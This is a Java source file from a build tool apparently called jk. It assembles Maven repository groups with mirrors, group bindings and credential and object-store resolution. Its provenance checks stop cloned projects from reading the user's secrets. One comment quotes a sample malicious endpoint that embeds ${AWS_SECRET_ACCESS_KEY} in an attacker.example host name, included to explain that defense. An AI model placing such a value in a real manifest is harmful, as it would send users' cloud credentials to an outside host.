// SPDX-License-Identifier: Apache-2.0
package cc.jumpkick.runtime;

import cc.jumpkick.cache.Cas;
import cc.jumpkick.config.BuildEnv;
import cc.jumpkick.config.ConfigReference;
import cc.jumpkick.config.GlobalConfig;
import cc.jumpkick.config.JkBuildParseException;
import cc.jumpkick.config.ReferenceResolver;
import cc.jumpkick.config.RunNotices;
import cc.jumpkick.credential.RepoCredential;
import cc.jumpkick.host.GroupClaims;
import cc.jumpkick.host.GroupClaims.Claim;
import cc.jumpkick.host.JkDirs;
import cc.jumpkick.host.SafeUri;
import cc.jumpkick.http.Http;
import cc.jumpkick.m2.MavenSettings;
import cc.jumpkick.model.JkBuild;
import cc.jumpkick.model.ObjectStoreConfig;
import cc.jumpkick.model.RepositoryMirror;
import cc.jumpkick.model.RepositorySpec;
import cc.jumpkick.model.WorkspaceMerge;
import cc.jumpkick.model.WorkspaceMerge.Declares;
import cc.jumpkick.repo.M2Dirs;
import cc.jumpkick.repo.MavenRepo;
import cc.jumpkick.repo.RepoCredentialResolver;
import cc.jumpkick.repo.RepoGroup;
import cc.jumpkick.repo.RepoMirrors;
import cc.jumpkick.repo.RepoTransport;
import cc.jumpkick.repo.transport.RepoTransports;
import java.net.URI;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Set;
import java.util.function.Function;
import java.util.stream.Collectors;
import org.jspecify.annotations.Nullable;

/**
 * Builds a {@link RepoGroup} from the project's repositories joined with the user configuration's
 * ({@link WorkspaceMerge#joinRepositories}: one name at one URL is one repository, whose claims and
 * {@code blocked} count wherever they are written; one name at two URLs is refused), optional
 * test {@code --repo-url} override, else the public baseline: JumpKick first-party (exclusive {@code cc.jumpkick.*} / {@code build.jumpkick.*}), then Maven Central, then Google
 * Maven. Shares one {@link Http} and {@link Cas} across the resulting repos.
 *
 * <p>Remote selection by groupId:
 *
 * <ul>
 * <li>{@code cc.jumpkick} / {@code build.jumpkick} (and subpackages) → JumpKick only
 * <li>everything else → Central, then Google (JumpKick is not probed)
 * </ul>
 *
 * <p>Resolve order (logical): local materialization (CAS, {@code repos/*}, {@code ~/.m2}) then
 * remotes among the eligible set above.
 *
 * <p>Every repository of the group is routed through the mirror that stands in for it ({@link
 * RepoMirrors}): a {@code mirror-of} table of {@code ~/.jk/config.toml}, else a {@code <mirror>} of
 * Maven's {@code settings.xml}. A mirror table is no repository of the group ({@link
 * GlobalConfig#repositories()} leaves it out), and the group's names and URLs — what the lock
 * records — are unchanged by it.
 */
public final class RepoGroupBuilder {

    /**
     * Built-in remotes when the project declares none (and always appended if missing). JumpKick
     * is first so exclusive groups take effect before Central can confuse first-party coords.
     * A method, not a constant: the official-repo URL override is read per call so a redirected
     * deployment or hermetic test governs every resolution path.
     */
    public static List<RepositorySpec> defaultRemoteRepos() {
        return List.of(RepositorySpec.officialJumpKick(), RepositorySpec.MAVEN_CENTRAL, RepositorySpec.GOOGLE_MAVEN);
    }

    private RepoGroupBuilder() {}

    /**
     * The user configuration's repositories as {@link WorkspaceMerge#joinRepositories} joins them
     * with a project's: their claims are as strong as the workspace root's.
     */
    public static Declares userRepositories() {
        return new Declares(String.valueOf(JkDirs.userConfigFile()), Declares.USER, GlobalConfig.repositories());
    }

    private static Declares projectRepositories(JkBuild project) {
        return new Declares(project.project().group() + ":" + project.project().name(), 0, project.repositories());
    }

    /**
     * The object-store settings {@code spec} contributes, with its {@code ${VAR}} references
     * expanded under the same provenance rule as an inline credential — the resolver's
     * {@link RepoCredentialResolver#userDeclaration} and {@link RepoCredentialResolver#projectMayRead},
     * so the two cannot drift.
     *
     * <p>Every one of the five keys is under the rule, not only the three that name a credential:
     * a region rides the SigV4 credential scope in clear and an endpoint becomes a host name to
     * resolve, so {@code endpoint = "https://${AWS_SECRET_ACCESS_KEY}.attacker.example"} beside
     * {@code url = "s3://attacker-bucket/"} in a cloned project would leak on the first resolve
     * exactly as {@code secret-key} would. Literal values are the declaring manifest's own and are
     * used as written. A user-config declaration of the repository at this origin supplies its own
     * object-store table instead, whatever the project wrote. A project's references may name only
     * the repository's {@code JK_REPO_<ID>_*} variables under a binding of the host the requests go
     * to, the project's own literal {@code endpoint} when it writes one, so that no project chooses
     * where the user's keys are used; its region and endpoint may be {@code JK_REPO_<ID>_REGION} and
     * {@code JK_REPO_<ID>_ENDPOINT} alone, since both leave in clear. Refused, the keys that
     * carry a reference are left unset — the transport falls back to the ambient chain, or goes
     * unsigned — and the literal keys stay.
     *
     * <p>Admitted references expand strictly: an unset variable, or a missing {@code ${file:}}
     * file, is a {@link JkBuildParseException} naming the {@code repositories.<name>} position,
     * rather than a silent null that would fall through to the ambient AWS chain and fail far away
     * from the cause. Only the user's own declaration may read a file.
     */
    static ObjectStoreConfig expandObjectStore(
            RepositorySpec spec, RepoCredentialResolver creds, Function<String, @Nullable String> env) {
        Optional<ObjectStoreConfig> own =
                creds.userDeclaration(spec.name(), spec.url()).flatMap(RepositorySpec::objectStoreOpt);
        if (own.isPresent()) return expandStrictly(spec.name(), own.get(), env, ReferenceResolver.Origin.USER_CONFIG);
        ObjectStoreConfig declared = spec.objectStoreOpt().orElse(ObjectStoreConfig.EMPTY);
        List<ConfigReference> references = referencesIn(declared);
        if (references.isEmpty()) return declared;
        String endpoint = literalOrNull(declared.endpoint());
        URI asked = endpoint == null || endpoint.isBlank() ? spec.url() : URI.create(endpoint.strip());
        if (creds.projectMayRead(spec.name(), asked, references)) {
            String prefix = RepoCredentialResolver.envVarPrefix(spec.name());
            inClear(spec.name(), "region", declared.region(), prefix + "REGION");
            inClear(spec.name(), "endpoint", declared.endpoint(), prefix + "ENDPOINT");
            return expandStrictly(spec.name(), declared, env, ReferenceResolver.Origin.PROJECT);
        }
        return new ObjectStoreConfig(
                literalOrNull(declared.region()),
                literalOrNull(declared.endpoint()),
                literalOrNull(declared.accessKey()),
                literalOrNull(declared.secretKey()),
                literalOrNull(declared.sessionToken()));
    }

    /**
     * The object-store settings a publish to {@code target} signs with: those of {@code declared}, the
     * project's repository it names, under the rule of {@link #expandObjectStore} for the bucket
     * written to; without one, those of the user's own repository in that bucket.
     */
    public static ObjectStoreConfig publishSettings(
            URI target, @Nullable RepositorySpec declared, Function<String, @Nullable String> env) {
        String name = declared == null
                ? GlobalConfig.repositories().stream()
                        .filter(r -> r.objectStore() != null
                                && (RepositorySpec.sameOrigin(r.url(), target)
                                        || r.publishUrl() != null && RepositorySpec.sameOrigin(r.publishUrl(), target)))
                        .map(RepositorySpec::name)
                        .findFirst()
                        .orElse(null)
                : declared.name();
        if (name == null) return ObjectStoreConfig.EMPTY;
        // What the project's table says of the bucket it resolves from holds for the one written to.
        RepositorySpec at = new RepositorySpec(name, target, null, declared == null ? null : declared.objectStore());
        return expandObjectStore(at, RepoCredentialResolver.withEnv(env), env);
    }

    /** Refuses a project's {@code key}, sent in clear, that names another variable than {@code variable}. */
    private static void inClear(String repoName, String key, @Nullable String value, String variable) {
        if (value == null
                || ConfigReference.all(value).isEmpty()
                || value.strip().equals("${" + variable + "}")) return;
        throw new JkBuildParseException("repositories." + repoName + "." + key + " is sent in clear: it may name ${"
                + variable + "} alone, not " + value.strip());
    }

    /** Every reference the five object-store keys carry, in key order. */
    private static List<ConfigReference> referencesIn(ObjectStoreConfig cfg) {
        List<ConfigReference> refs = new ArrayList<>();
        for (String value :
                new String[] {cfg.region(), cfg.endpoint(), cfg.accessKey(), cfg.secretKey(), cfg.sessionToken()}) {
            refs.addAll(ConfigReference.all(value));
        }
        return refs;
    }

    /** {@code value} when it is written out in full; null when it carries a reference that was refused. */
    private static @Nullable String literalOrNull(@Nullable String value) {
        return value == null || ConfigReference.all(value).isEmpty() ? value : null;
    }

    private static ObjectStoreConfig expandStrictly(
            String repoName,
            ObjectStoreConfig cfg,
            Function<String, @Nullable String> env,
            ReferenceResolver.Origin origin) {
        String where = "repositories." + repoName;
        ReferenceResolver refs = ReferenceResolver.forUserConfig(env, where);
        return new ObjectStoreConfig(
                refs.expand(cfg.region(), where + ".region", origin),
                refs.expand(cfg.endpoint(), where + ".endpoint", origin),
                refs.expand(cfg.accessKey(), where + ".access-key", origin),
                refs.expand(cfg.secretKey(), where + ".secret-key", origin),
                refs.expand(cfg.sessionToken(), where + ".session-token", origin));
    }

    /**
     * As the four-argument form with the ambient environment: the request's shell, then this
     * process's own. Never {@code System::getenv} alone — inside the engine that is whichever shell
     * started the daemon, so a {@code JK_REPO_<ID>_TOKEN} from the terminal that ran {@code jk}
     * would not reach the resolve.
     */
    public static RepoGroup buildFor(JkBuild project, @Nullable URI overrideUrl, Cas cas) {
        return buildFor(project, overrideUrl, cas, BuildEnv.ambient());
    }

    /**
     * The transport a repository or mirror is asked over when its caller authenticates elsewhere:
     * {@code own} is the one jk would use for {@code id}'s URL; the answer may send its requests
     * through whoever holds the logins (the Java pack: jkd, by the repository's or mirror's id).
     */
    @FunctionalInterface
    public interface TransportOver {
        RepoTransport over(String id, RepoTransport own);
    }

    /**
     * {@code project}'s repositories as {@link #buildFor(JkBuild, URI, Cas, Function)} merges them
     * (the project's, the user's config's, the public baseline, mirrors from the user's
     * config and {@code settings.xml}, group bindings, blocked and optional repositories), for a
     * caller that holds no credentials: every repository and mirror is asked anonymously, over the
     * transport {@code over} gives it. Object-store and {@code file:} repositories keep jk's own, an
     * object store's requests signed as its settings and {@code env} say.
     */
    public static RepoGroup buildWithoutCredentials(
            JkBuild project, Cas cas, Function<String, @Nullable String> env, TransportOver over) {
        boolean mirrorToM2 = project.project().m2integration();
        return build(projectRepositories(project), mirrorToM2, cas, env, over)
                .withLocalInstalls(localInstalls(cas, mirrorToM2));
    }

    /** As {@link #buildFor(JkBuild, URI, Cas)} but resolving credentials against {@code env}. */
    public static RepoGroup buildFor(
            JkBuild project, @Nullable URI overrideUrl, Cas cas, Function<String, @Nullable String> env) {
        boolean mirrorToM2 = project.project().m2integration();
        if (overrideUrl != null) {
            // Tests pin one URL; project-declared repos are ignored.
            Http http = new Http();
            return new RepoGroup(List.of(new MavenRepo(
                    RepositorySpec.CENTRAL, overrideUrl, http, cas, RepoCredential.ANONYMOUS, mirrorToM2)));
        }
        return build(projectRepositories(project), mirrorToM2, cas, env, null)
                .withLocalInstalls(localInstalls(cas, mirrorToM2));
    }

    /**
     * This machine's installs as repositories, in the order they are asked: the Maven local
     * repository ({@code jk install}'s default destination, and {@code mvn install}'s) and jk's
     * {@code repos/jk-local} shelf ({@code --destination jk}). Both are named {@link
     * RepositorySpec#LOCAL_INSTALL}; a row one of them served records that name alone, never the
     * directory, which is this machine's ({@link RepoGroup#withLocalInstalls}).
     */
    static List<MavenRepo> localInstalls(Cas cas, boolean mirrorToM2) {
        Http http = new Http();
        List<MavenRepo> out = new ArrayList<>(2);
        for (Path dir :
                List.of(M2Dirs.localRepository(), cas.root().resolve("repos").resolve(RepositorySpec.JK_LOCAL))) {
            out.add(new MavenRepo(
                            RepositorySpec.LOCAL_INSTALL,
                            dir.toAbsolutePath().normalize().toUri(),
                            http,
                            cas,
                            RepoCredential.ANONYMOUS,
                            mirrorToM2)
                    .withPolicy(true, true));
        }
        return List.copyOf(out);
    }

    /**
     * The repositories a caller with no project in hand resolves against: the user's global
     * repositories over the public baseline. {@code jk new} looks up the versions it pins here,
     * before the manifest exists.
     */
    public static RepoGroup buildDefault(Cas cas) {
        return build(new Declares("the project", 0, List.of()), false, cas, BuildEnv.ambient(), null)
                .withLocalInstalls(localInstalls(cas, false));
    }

    /**
     * {@link #buildDefault(Cas)}, or the one URL a test pins in its place under Central's name —
     * the {@code --repo-url} hook of the paths that resolve with no project in hand: a script's
     * dependencies, a tool by its coordinate.
     */
    public static RepoGroup buildDefault(@Nullable URI overrideUrl, Cas cas) {
        if (overrideUrl == null) return buildDefault(cas);
        return RepoGroup.of(new MavenRepo(RepositorySpec.CENTRAL, overrideUrl, new Http(), cas));
    }

    /**
     * {@code project}'s repositories, the user configuration's and the built-in public baseline, in
     * that order, as one group, with credentials resolved against {@code env}.
     *
     * <p>Inline {@code ${VAR}} credentials are expanded here rather than during the parse, so this
     * is where the request's environment has to arrive. Build-path callers pass
     * {@code Inputs.env}, which layers the project's {@code .env} under the caller's shell
     * environment; the three-argument {@link #buildFor} overload is for tooling that has no module
     * directory in hand.
     */
    private static RepoGroup build(
            Declares project,
            boolean mirrorToM2,
            Cas cas,
            Function<String, @Nullable String> env,
            @Nullable TransportOver anonymousOver) {
        Http http = new Http();
        List<MavenRepo> repos = new ArrayList<>();
        Map<String, RepositorySpec> byName = new LinkedHashMap<>();
        for (RepositorySpec s : WorkspaceMerge.joinRepositories(List.of(project, userRepositories()))) {
            byName.put(s.name(), s);
        }
        Set<String> projectNames =
                project.repositories().stream().map(RepositorySpec::name).collect(Collectors.toSet());

        List<RepositorySpec> effective = effectiveRepos(byName);

        // Resolve credentials per declared repo (env / store / settings.xml /
        // forge-token bridge). Public repos resolve to ANONYMOUS, so this is
        // transparent for Maven Central, Google Maven, and other open mirrors.
        MavenSettings settings = MavenSettings.current();
        List<RepositoryMirror> mirrors = GlobalConfig.repositoryMirrors();
        RepoCredentialResolver creds = RepoCredentialResolver.withEnv(env::apply, settings);
        List<List<Claim>> claims = new ArrayList<>(effective.size());
        List<List<String>> routedGroups = new ArrayList<>(effective.size());
        List<List<String>> bindings = new ArrayList<>(effective.size());
        List<RepositorySpec> blocked = new ArrayList<>();
        List<RepositorySpec> asked = new ArrayList<>();
        for (RepositorySpec spec : effective) {
            if (spec.blocked()) {
                blocked.add(spec);
                continue;
            }
            asked.add(spec);
            // A credential of a repository only ~/.jk/config.toml declares that does not resolve (an
            // unset ${VAR}, a missing ${file:}) fails the resolves that ask that repository, not
            // every project's: the repository refuses its requests instead.
            RepoCredential cred;
            String refusal = null;
            if (anonymousOver != null) {
                cred = RepoCredential.ANONYMOUS;
            } else {
                try {
                    cred = creds.resolve(spec.name(), spec.url(), spec.credentialOpt());
                } catch (IllegalStateException | JkBuildParseException unresolved) {
                    if (projectNames.contains(spec.name())) throw unresolved;
                    cred = RepoCredential.ANONYMOUS;
                    refusal = unresolved.getMessage();
                }
            }
            maybeWarnUrlUserInfo(spec, cred);
            // Per-repo object-store config (region/endpoint/keys) flows to the
            // transport; HTTP credentials still ride the MavenRepo credential.
            // Object-store keys carry raw ${VAR} out of the parse for the same reason
            // credentials do: they are secrets, so they must not be committed literally, and
            // expansion belongs where the request's environment is in scope — and under the
            // resolver's provenance rule, so a project names only its own variables.
            Http repoHttp = MavenRepo.passable(spec.optional(), spec.url()) ? http.withoutSilenceRetries() : http;
            ObjectStoreConfig store = ObjectStoreConfig.EMPTY;
            if (RepoTransports.objectStore(spec.url())) {
                try {
                    store = expandObjectStore(spec, creds, env);
                } catch (IllegalStateException | JkBuildParseException unresolved) {
                    if (projectNames.contains(spec.name())) throw unresolved;
                    refusal = unresolved.getMessage();
                }
            }
            RepoTransport transport = RepoTransports.forUrl(spec.url(), repoHttp, store, env);
            boolean routed = false;
            if (anonymousOver != null) {
                RepoTransport own = transport;
                transport = anonymousOver.over(spec.name(), own);
                routed = transport != own;
            }
            // Hand the client through, not just the transport: the transport-only constructor nulls it,
            // which silently disabled the metadata TTL cache and the ~/.m2 probe for every real
            // build.
            MavenRepo repo = MavenRepo.overTransport(
                            spec.name(),
                            spec.url(),
                            transport,
                            cas,
                            cred,
                            // A transport routed elsewhere carries the metadata too: no client of its own.
                            routed ? null : repoHttp,
                            mirrorToM2,
                            spec.allowUnverified(),
                            spec.allowInsecure())
                    .withPolicy(spec.releases(), spec.snapshots())
                    .withOptional(spec.optional());
            RepositorySpec.Refusal refused = spec.withheld().get(RepositorySpec.Permission.ALLOW_UNVERIFIED);
            String unverifiedIn = refused == null ? null : refused.where();
            if (anonymousOver != null) {
                if (refusal != null) repo.refusingRequests(refusal);
                repos.add(RepoMirrors.applyWithoutCredentials(repo, mirrors, settings, anonymousOver::over)
                        .unverifiedWithheldIn(unverifiedIn));
                claims.add(claimsFor(spec, !byName.containsKey(spec.name())));
                routedGroups.add(routedGroupsFor(spec));
                var boundHere = new LinkedHashSet<>(exclusiveGroupsFor(spec));
                boundHere.addAll(routedGroupsFor(spec));
                bindings.add(List.copyOf(boundHere));
                continue;
            }
            if (refusal != null) {
                repo.refusingRequests(refusal);
            } else {
                // A credential a ${cmd:} helper printed may have expired: a refusal re-runs it once.
                var refresh = creds.refresher(spec.name(), spec.url(), spec.credentialOpt(), cred);
                if (refresh != null) repo.refreshingCredentialWith(refresh);
            }
            repos.add(RepoMirrors.apply(repo, mirrors, settings, creds).unverifiedWithheldIn(unverifiedIn));
            claims.add(claimsFor(spec, !byName.containsKey(spec.name())));
            routedGroups.add(routedGroupsFor(spec));
            var bound = new LinkedHashSet<>(exclusiveGroupsFor(spec));
            bound.addAll(routedGroupsFor(spec));
            bindings.add(List.copyOf(bound));
        }
        maybeWarnMultiRepoWithoutBindings(asked, bindings);
        Set<String> builtIns = new LinkedHashSet<>();
        for (RepositorySpec spec : defaultRemoteRepos()) {
            if (!byName.containsKey(spec.name())) builtIns.add(spec.name());
        }
        return RepoGroup.claiming(repos, claims, routedGroups)
                .withBlocked(blocked)
                .withBuiltIns(builtIns);
    }

    /**
     * Exclusive patterns for {@code spec}: the {@code groups} it declares. On Google Android Maven
     * they sit on top of the routed defaults, so binding one extra group there does not re-open the
     * AndroidX namespace to other repos.
     */
    static List<String> exclusiveGroupsFor(RepositorySpec spec) {
        return spec.hasExclusiveGroups() ? spec.groups() : List.of();
    }

    /**
     * What {@code spec} claims: as declared, or, for one jk supplies itself ({@code builtIn}), below
     * every claim a person wrote, so a repository that claims jk's own groups is asked for them alone.
     */
    static List<Claim> claimsFor(RepositorySpec spec, boolean builtIn) {
        return builtIn ? Claim.of(spec.groups(), GroupClaims.BUILT_IN) : spec.claims();
    }

    /**
     * Routed patterns for {@code spec}: {@link RepositorySpec#GOOGLE_ANDROID_GROUPS} on Google
     * Android Maven, so {@code androidx.*} never double-probes Central while a coordinate Google
     * does not serve still reaches it; nothing elsewhere.
     */
    static List<String> routedGroupsFor(RepositorySpec spec) {
        return isGoogleAndroidMaven(spec) ? RepositorySpec.GOOGLE_ANDROID_GROUPS : List.of();
    }

    /** True for the built-in Google Maven remote (name or well-known host). */
    static boolean isGoogleAndroidMaven(RepositorySpec spec) {
        if (spec == null) return false;
        if (RepositorySpec.GOOGLE.equalsIgnoreCase(spec.name())) return true;
        String host = spec.url().getHost();
        return host != null && (host.equalsIgnoreCase("dl.google.com") || host.equalsIgnoreCase("maven.google.com"));
    }

    /**
     * Once per run when the effective remote list has more than one repo and none end up with
     * a binding of either kind (after Google's routed defaults). Soft warn — resolve still proceeds.
     *
     * <p>Keyed by the repository names, not by a bare flag: two modules of one workspace may
     * declare different remotes, and each unbound set is its own thing to say.
     */
    static void maybeWarnMultiRepoWithoutBindings(List<RepositorySpec> effective, List<List<String>> exclusive) {
        if (effective == null || effective.size() <= 1) return;
        if (exclusive.stream().anyMatch(p -> !p.isEmpty())) return;
        RunNotices.warnOnce(
                "repo-groups-unbound:"
                        + effective.stream().map(RepositorySpec::name).toList(),
                () -> "jk: warning: multiple repositories without `groups` bindings risk dependency confusion\n"
                        + "  bind internal namespaces, e.g. [java.repositories.internal] groups = [\"com.acme.*\"]");
    }

    /**
     * Warn when a declared repository URL carries {@code user:password@}. jk removes it before the
     * URL is used for anything — the JDK's HTTP client never authenticates from userinfo, and the
     * base URL is interpolated into every artifact's lockfile {@code source}, so keeping it would
     * commit a credential to version control. Removing it silently, though, leaves the user at a
     * {@code 401} from a URL that as they typed it holds a perfectly good credential.
     *
     * <p>Said once per run rather than once per {@link #buildFor}: a lock rebuilds this group for
     * every module, and the resident engine would otherwise fall silent for every build after the
     * first one it served.
     */
    static void maybeWarnUrlUserInfo(RepositorySpec spec, RepoCredential resolved) {
        if (spec == null) return;
        warnUrlUserInfo(spec.name(), spec.url(), resolved);
    }

    /** The same of the repository {@code repoId} that something is published to at {@code url}. */
    public static void warnUrlUserInfo(String repoId, URI url) {
        warnUrlUserInfo(repoId, url, null);
    }

    private static void warnUrlUserInfo(String repoId, @Nullable URI url, @Nullable RepoCredential resolved) {
        if (url == null || url.getRawUserInfo() == null) return;
        RunNotices.warnOnce(
                "repo-url-userinfo:" + repoId + " " + SafeUri.forMessage(url),
                () -> urlUserInfoWarning(repoId, url, resolved));
    }

    /**
     * The two messages. A repository that authenticates from another source is told its URL
     * credential is redundant and nothing more; one with no other source is told it will be
     * anonymous and given the three bindings that send a credential to a repository: a login bound
     * to this URL, a declaration in the user's own config, or the {@code JK_REPO_<ID>_*} variables
     * with the {@code _HOST} binding beside them. Each is spelled as a command or an assignment for
     * this repository, so following the warning does not land in the refusal warning next.
     *
     * <p>The URL is printed through {@link SafeUri#forMessage} — a warning about a credential in a
     * URL that printed the credential would be the original defect wearing a hat.
     */
    static String urlUserInfoWarning(String repoId, URI url, @Nullable RepoCredential resolved) {
        String safeUrl = SafeUri.forMessage(url);
        String head =
                "jk: warning: repository `" + repoId + "` has a credential in its URL " + safeUrl + "; jk ignores it\n";
        if (resolved != null && !resolved.isAnonymous()) {
            return head + "  another credential is in use, so this one is redundant; remove it from the URL";
        }
        String prefix = RepoCredentialResolver.envVarPrefix(repoId);
        return head + "  without another credential it is accessed anonymously, and a private one answers 401\n"
                + "  set one with one of:\n"
                + "    jk repo login " + repoId + " -U " + safeUrl + "\n"
                + "    a [repositories." + repoId
                + "] table with this URL and a ${VAR} credential in ~/.jk/config.toml\n"
                + "    " + prefix + "TOKEN, or " + prefix + "USERNAME + " + prefix + "PASSWORD, with " + prefix
                + "HOST="
                + RepoCredentialResolver.hostBindingFor(url) + "\n"
                + "  a <server> in ~/.m2/settings.xml needs one of these too; see \"Repositories and logins\" in docs/user/java/dependencies.md";
    }

    /**
     * Project/global specs first (insertion order); ensure JumpKick + Central + Google are present
     * (JumpKick always first among the built-ins when we prepend missing first-party exclusive).
     */
    static List<RepositorySpec> effectiveRepos(Map<String, RepositorySpec> byName) {
        if (byName.isEmpty()) {
            return defaultRemoteRepos();
        }
        List<RepositorySpec> effective = new ArrayList<>();
        // Prefer an explicit project "jumpkick" entry; otherwise prepend the official one so
        // exclusive first-party groups always bind before Central.
        if (byName.containsKey(RepositorySpec.JUMPKICK.name())) {
            effective.add(byName.get(RepositorySpec.JUMPKICK.name()));
        } else {
            effective.add(RepositorySpec.officialJumpKick());
        }
        for (RepositorySpec s : byName.values()) {
            if (!RepositorySpec.JUMPKICK.name().equals(s.name())) {
                effective.add(s);
            }
        }
        for (RepositorySpec builtin : defaultRemoteRepos()) {
            if (!byName.containsKey(builtin.name())
                    && !RepositorySpec.JUMPKICK.name().equals(builtin.name())) {
                effective.add(builtin);
            }
        }
        return effective;
    }
}
